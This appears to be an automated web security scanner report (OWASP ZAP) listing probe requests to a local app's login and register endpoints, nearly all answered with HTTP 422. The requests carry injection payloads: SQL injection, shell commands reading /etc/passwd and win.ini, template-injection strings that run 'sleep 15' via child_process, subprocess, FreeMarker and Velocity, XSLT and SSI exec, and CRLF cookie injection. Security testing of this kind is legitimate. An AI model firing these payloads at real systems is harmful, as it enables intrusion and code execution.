* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("OnSOahrQVERqZwByComQlCYqkcDiFsJhmfJvfKVBTduNXnPKhboJywjarTogjPaXEiCXGgNeWuPGMTWxHntugClYBCnDFYrIIrRvaLSIUJPrFYViWDDpTPGGcEPdOnaiYbjVBvCMMHHCxdYTSoBUCgoWlLMuYbdtnlOhHjocDdiAXBHXsfKLrhUWOEmRwWfhmhmxkuhVDLGLRpoMJvXcGwpIDOjrbdoJZdZrSQIPwvBxnHSYTlphHUadWhSlXyaUTMwLjOBamiVTCOAMWpFuiSWJxImkKYfRXEXIoqctavvVoPFuaTjouqoArUISiRIweClKShCSWehdRoUyBCVtEyDWeBuMOnICRuXktWOIwrOEgjJDrNtRjoWJutqlieDVqpPOCSIBDpXBXYbWJnasAUiybpYkLfYWZJeRDKFuiANZWlsrioXBVXgaLoLilnUNwqStagNuiZSGPUunfuIOMMXboGgrEBAdqqEkxpFxowPEMYMVYSQeVcMIuMoagJL)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("Set-cookie: Tamper=96127b2a-84a0-47e6-8bea-a3ebc11fc761")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"+response.write(390,771*129,039)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any?\nSet-cookie: Tamper=96127b2a-84a0-47e6-8bea-a3ebc11fc761")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any?\r\nSet-cookie: Tamper=96127b2a-84a0-47e6-8bea-a3ebc11fc761")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any?\r\nSet-cookie: Tamper=96127b2a-84a0-47e6-8bea-a3ebc11fc761\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any\nSet-cookie: Tamper=96127b2a-84a0-47e6-8bea-a3ebc11fc761")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any\r\nSet-cookie: Tamper=96127b2a-84a0-47e6-8bea-a3ebc11fc761")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("any\r\nSet-cookie: Tamper=96127b2a-84a0-47e6-8bea-a3ebc11fc761\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("response.write(390,771*129,039)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj 5801*6598 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj#set($x=9798*9392)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj#{7053*3374}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj${8639*4139}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj<%=4922*6633%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj<p th:text=\"${3409*2916}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{#4923*9283}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{1145*5830}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{@4365*3099}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{@math key=\"3663\" method=\"multiply\" operand=\"8626\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{{20130|add:40610}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{{6636*9502}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{{=1207*7668}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("zj{{print \"5473\" \"9600\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login
  * Node Name: `http://host.docker.internal:3299/api/auth/login ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/login/
  * Node Name: `http://host.docker.internal:3299/api/auth/login/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
